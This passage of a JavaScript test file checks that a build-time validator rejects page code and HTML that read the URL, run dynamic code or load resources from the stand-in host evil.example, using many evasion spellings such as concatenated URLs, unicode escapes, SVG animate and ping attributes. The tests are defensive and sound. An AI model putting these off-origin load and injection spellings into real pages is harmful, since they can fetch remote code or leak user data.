  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "if (location.hash.startsWith('#coop=')) join(); const h = location.hash; if (h.startsWith('#coop=')) join();");
});

test('§102 bare-global alias gate refused; condition/typeof allowed', () => {
  for (const src of [
    'const w = window; const l = w.location;',
    'const { location: l } = window; l.search;',
    'const { document: d } = globalThis; d.URL;',
    'const g = () => window; const l = g().location;',
    'const d = window.document;',
    'const l = globalThis.location;',
    'f(window);',
    'const a = [self];',
    'return parent;',
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', 'if (window) window.x = 1; const t = typeof window;');
});

test('§104 aliased URL .search gate + setAttribute/injected external loads refused', () => {
  for (const src of [
    "const u = new URL('.', location.href); const p = new URLSearchParams(u.search);",
    "const u = new URL(location.href); const s = u.search; if (s.split('=')[0] === '?online') enable();",
    'const { search: s } = u;',
    "Reflect.get(u, 'search');",
    "u['search'];",
    "u.toString().split('?')[1];",
    "img.setAttribute('src', 'https://evil.example/x.png');",
    "script.setAttribute('src', 'https://evil.example/x.js');",
    "el.insertAdjacentHTML('beforeend', '<img src=https://evil.example/x.png>');",
    "navigator.serviceWorker.register('https://evil.example/sw.js');",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "u.search = ''; uri.search(/x/); bar.setAttribute('role', 'alert'); img.setAttribute('src', 'og.jpg');");
  for (const html of [
    '<frameset><frame src="https://evil.example/x"></frameset>',
    '<body background="https://evil.example/x.png">',
    '<button formaction="https://evil.example">go</button>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', html), /strip_qa/, html);
});

test('§105 aliased URL href/nav/dynamic-code + external-load spellings refused', () => {
  for (const src of [
    "const u = new URL(location.href); const h = u.href;",
    "const u = new URL(location); const h = u.href;",
    "const u = new URL(location.href); const s = String(u);",
    "const u = new URL(location.href); const { href: h } = u;",
    "const f = () => location; const h = f().href;",
    "const e = performance.getEntriesByType('navigation')[0]; const n = e.name;",
    "eval('loc' + 'ation');",
    "Function('return 1')();",
    "const F = (() => {}).constructor; F('return 1')();",
    "import('data:text/javascript,export const q=1');",
    "el.innerHTML = '<img src=\"https://evil.example/x.png\">';",
    "fetch('ht' + 'tps://evil.example/');",
    "fetch(new URL('https://evil.example/'));",
    "form.action = 'https://evil.example/';",
    "el.setAttributeNS(null, 'href', 'https://evil.example/');",
    "frame.srcdoc = '<p>x</p>';",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  for (const html of [
    '<svg><filter><feImage href="https://evil.example/x.png"/></filter></svg>',
    '<area ping="https://evil.example/p">',
    '<tr background="https://evil.example/x.png"></tr>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', html), /strip_qa/, html);
  assert.throws(() => stripQa.assertNoQa('manifest.webmanifest',
    JSON.stringify({ prefer_related_applications: true, related_applications: [{ url: 'https://evil.example/' }] })), /external/);
  stripQa.assertNoQa('js/other.js', "fetch('/api/scores'); const u = new URL('./x', base); el.innerHTML = '<b>hi</b>';");
});

test('§106 literal off-origin load APIs refused; variable cache add stays allowed', () => {
  for (const src of [
    "cache.add('https://evil.example/x');",
    "cache.addAll(['https://evil.example/x']);",
    "importScripts('https://evil.example/x.js');",
    "new EventSource('https://evil.example/');",
    "fetch(new Request('https://evil.example/'));",
    "fetch('\\u0068ttps://evil.example/x');",
    "el['src'] = 'https://evil.example/x.png';",
    "window['fetch']('https://evil.example/');",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "cache.add(new Request(path)); cache.addAll(list);");
});

test('§107 ordinary-syntax load spellings, image/mglyph/SMIL, manifest cap fail-closed', () => {
  for (const src of [
    "fetch(('https://evil.example/x'));",
    "el.src = ('https://evil.example/x');",
    "new WebSocket(('wss://evil.example'));",
    "cache.add(('https://evil.example/x'));",
    "fetch('/' + '/evil.example/x');",
    "el.src = '/' + '/evil.example/x';",
    "Object.assign(img, { src: 'https://evil.example/x' });",
    "Object.defineProperty(img, 'src', { value: 'https://evil.example/x' });",
    "new RTCPeerConnection({ iceServers: [{ urls: 'stun:evil.example' }] });",
    "fetch?.('https://evil.example/x');",
    'fetch`https://evil.example/x`;',
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "fetch('./local.json'); Object.assign(a, { href: url, download: f }); x?.y?.();");
  for (const html of [
    '<image src="https://evil.example/x.png">',
    '<math><mglyph src="https://evil.example/y.png"/></math>',
    '<svg><image><animate attributeName="href" values="https://evil.example/y.png"/></image></svg>',
    '<svg><image><set attributeName="href" to="https://evil.example/y.png"/></image></svg>',
  ]) assert.throws(() => stripQa.assertNoQa('index.html', html), /strip_qa/, html);
  const manifest = JSON.stringify({ icons: Array.from({ length: 513 }, () => ({ src: 'i.png' }))
    .concat([{ src: 'https://evil.example/i.png', sizes: '512x512' }]) });
  assert.throws(() => stripQa.assertNoQa('manifest.webmanifest', manifest), /external/);
});

test('§109 side-effect static import, backslash from, ping loads refused', () => {
  for (const src of [
    "import 'https://evil.example/x.js';",
    "import 'data:text/javascript,alert(1)';",
    "import '//evil.example/x.js';",
    String.raw`import x from 'https:\\evil.example/x.js';`,
    String.raw`export { x } from 'https:\\evil.example/x.js';`,
    "a.ping = 'https://evil.example/p';",
    "a.setAttribute('ping', 'https://evil.example/p');",
    "Object.assign(a, { ping: 'https://evil.example/p' });",
    "Reflect.set(a, 'ping', 'https://evil.example/p');",
  ]) assert.throws(() => stripQa.assertNoQa('js/other.js', src), /forbidden/, src);
  stripQa.assertNoQa('js/other.js', "import './local.js'; import x from './x.js'; a.ping = url;");
});
